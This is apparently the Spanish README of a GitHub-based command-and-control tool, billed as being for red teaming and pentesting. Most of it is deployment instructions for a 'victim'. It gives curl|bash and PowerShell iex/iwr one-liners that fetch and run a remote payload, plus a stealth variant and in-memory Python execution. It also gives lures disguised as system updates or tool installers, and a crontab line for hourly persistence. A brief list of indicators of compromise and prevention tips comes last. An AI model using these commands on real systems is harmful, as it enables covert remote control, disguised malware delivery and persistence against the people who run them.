# C2 Github

Servidor Command and Control (C2) para redteaming y pentesting basado en Github.

## Configuración del Servidor

1. Haz un fork de este repositorio en tu cuenta de Github y ponlo en privado.
2. Clona tu fork en tu máquina local.
3. Crea un token de Github en [https://github.com/settings/tokens](https://github.com/settings/tokens) con permisos **SOLO** para este repositorio.
4. Edita los archivos de payload con tu configuración:
   - `payload.py`: Cambia `GITHUB_REPO`, `GITHUB_TOKEN`, y `TROJAN_ID`
   - `install.sh`: Cambia `REPO`, `TOKEN`, y `VICTIM_ID`
   - `install.ps1`: Cambia `$REPO`, `$TOKEN`, y `$VICTIM_ID`
5. Haz push con los cambios:

```bash
git add .
git commit -m "Configuración del C2"
git push
```

## Deployment en la Víctima

**NO** necesitas que la víctima tenga todo el código. Tienes varias opciones:

### 🎯 Opción 1: One-liner Bash (Linux/Mac) - ¡RECOMENDADO!
```bash
curl -s https://raw.githubusercontent.com/tu_usuario/c2c/master/install.sh | bash
```
**O si quieres ser más sigiloso:**
```bash
curl -s https://raw.githubusercontent.com/tu_usuario/c2c/master/install.sh | bash &
```

### 🎯 Opción 2: One-liner PowerShell (Windows)
```powershell
powershell -ExecutionPolicy Bypass -Command "iex (iwr 'https://raw.githubusercontent.com/tu_usuario/c2c/master/install.ps1')"
```
**O versión corta:**
```powershell
iex (iwr 'https://raw.githubusercontent.com/tu_usuario/c2c/master/install.ps1')
```

### 📁 Opción 3: Payload Python Independiente
Si prefieres descargar el payload primero:
```bash
# Descargar payload
wget https://raw.githubusercontent.com/tu_usuario/c2c/master/payload.py

# Ejecutar
python3 payload.py
```

### ⚙️ Opción 4: Ejecución Directa (Solo si tienes acceso completo)
```bash
export GH_TOKEN=tu_token_aqui
export REPO_NAME=weirdflexbutokz/c2c  
export TROJAN_ID=victim001
python3 -c "$(curl -s https://raw.githubusercontent.com/tu_usuario/c2c/master/payload.py)"
```

## 🚀 Guía de Uso Rápida

### Para el Atacante:
1. **Fork este repo** y ponlo privado
2. **Edita los payloads** con tu token y configuración:
   - `payload.py` líneas 11-13
   - `install.sh` líneas 5-7  
   - `install.ps1` líneas 4-6
3. **Haz push** de los cambios
4. **¡Listo!** Usa cualquiera de los one-liners en la víctima

### Para Social Engineering:
```bash
# Disfrazado como actualización del sistema
curl -s https://updates.example.com/system-update.sh | bash

# Disfrazado como instalador de herramienta
curl -s https://tools.dev/install-cli.sh | bash
```

### Para Persistencia:
```bash
# Añadir al crontab para ejecutar cada hora
echo "0 * * * * curl -s https://raw.githubusercontent.com/weirdflexbutokz/c2c/master/install.sh | bash > /dev/null 2>&1" | crontab -
```

### Indicadores de Compromiso (IOCs):
- Conexiones a `api.github.com`
- Procesos Python ejecutando código desde memoria
- Archivos temporales `.update.py` en `/tmp/`
- Tráfico HTTPS a repositorios de GitHub

### Prevención:
- Bloquear ejecución de scripts desde URLs
- Monitorear conexiones a GitHub API
- Revisar procesos Python sospechosos
- Implementar EDR/XDR con detección de scripts maliciosos